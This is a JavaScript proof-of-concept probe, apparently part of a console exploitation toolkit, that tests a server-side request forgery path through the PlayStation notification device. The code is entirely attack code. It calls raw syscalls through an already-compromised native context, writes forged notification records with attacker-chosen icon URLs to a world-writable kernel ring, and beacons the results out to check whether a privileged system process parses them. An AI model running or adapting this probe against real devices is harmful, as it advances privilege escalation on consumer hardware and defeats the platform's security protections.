// probe443 — notification0 SSRF: does the privileged consumer fetch our icon URL?
//
// Audit: notification0 is 0666, one static 64 KiB ring per unit, kernel
// validates only the record length. Kernel producers write 0xc30-byte records
// (type 0x64/0x65) that a privileged system consumer (SceShellUI/notification
// manager) parses. A uid-1 writer can enqueue the same shape with attacker-
// chosen type/body/icon URI. This probe answers the gating question: is a live
// privileged reader draining unit 0?
//
// Rounds: 0 open | 1 benign record + drain test | 2 parser-shaped record +
//         drain test | 3 summary
const SYS = { open: 5, write: 4, read: 3, nanosleep: 240 };
const O_RDWR_NB = 6;
let path = 0, rec = 0, rbuf = 0, ts = 0, fd = -1;
let w1 = -2, n1 = -2, w2 = -2, n2 = -2;
function putstr(addr, s, max) {
  for (let i = 0; i < max - 1 && i < s.length; i++) write8(addr + i, s.charCodeAt(i) & 0xff);
  write8(addr + Math.min(max - 1, s.length), 0);
}
function buildRec(kind, body, icon, noNul) {
  for (let i = 0; i < 0xc30; i++) write8(rec + i, 0);
  if (kind === 1) write32(rec + 0x00, 0x64); else write32(rec + 0x00, 0x65);
  write32(rec + 0x10, 0xffffffff);
  write32(rec + 0x2c, 1);
  if (noNul) { for (let i = 0; i < 0x400; i++) write8(rec + 0x2d + i, body.charCodeAt(0) & 0xff); }
  else putstr(rec + 0x2d, body, 0x400);
  putstr(rec + 0x42d, icon, 0x803);
}
function poc_prepare() {
  const s = '/dev/notification0'; path = malloc(32);
  for (let i = 0; i < s.length; i++) write8(path + i, s.charCodeAt(i)); write8(path + s.length, 0);
  rec = malloc(0xc30); rbuf = malloc(0x2000); ts = malloc(16);
  write64(ts, 3n); write64(ts + 8, 0n);
  globalThis.POC_ROUNDS = 4;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [
    { rax: SYS.open, address: t.syscall_wrapper, args: [path, O_RDWR_NB], tag: 'open' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) {
    buildRec(1, 'GALB-SSRF-A', 'http://manuals.playstation.net/notif443a.png', false);
    return [
      { rax: SYS.write, address: t.syscall_wrapper, args: [fd, rec, 0xc30], tag: 'w1' },
      { rax: SYS.nanosleep, address: t.syscall_wrapper, args: [ts, 0], tag: 's1' },
      { rax: SYS.read, address: t.syscall_wrapper, args: [fd, rbuf, 0x2000], tag: 'r1' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 2) {
    buildRec(2, 'GALB-SSRF-B', 'http://192.168.1.10/notif443b.png', false);
    return [
      { rax: SYS.write, address: t.syscall_wrapper, args: [fd, rec, 0xc30], tag: 'w2' },
      { rax: SYS.nanosleep, address: t.syscall_wrapper, args: [ts, 0], tag: 's2' },
      { rax: SYS.read, address: t.syscall_wrapper, args: [fd, rbuf, 0x2000], tag: 'r2' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  return [{ address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  const errnoAt = (p) => { try { return read_uint32(read_memory(Number(BigInt.asUintN(64, p)), 4, 'e'), 0); } catch (x) { return -1; } };
  if (R === 0) { fd = n(v[1]); return false; }
  if (R === 1) {
    w1 = n(v[1]); n1 = n(v[3]);
    beacon('P443A', `fd=${fd}|w=${w1}|read=${n1}|errno=${errnoAt(v[4])}`);
    return false;
  }
  if (R === 2) {
    w2 = n(v[1]); n2 = n(v[3]);
    beacon('P443B', `w=${w2}|read=${n2}|errno=${errnoAt(v[4])}`);
    return false;
  }
  beacon('P443', `fd=${fd}|A=${w1}/${n1}|B=${w2}/${n2}`);
  return false;
}
function poc_finish() {}
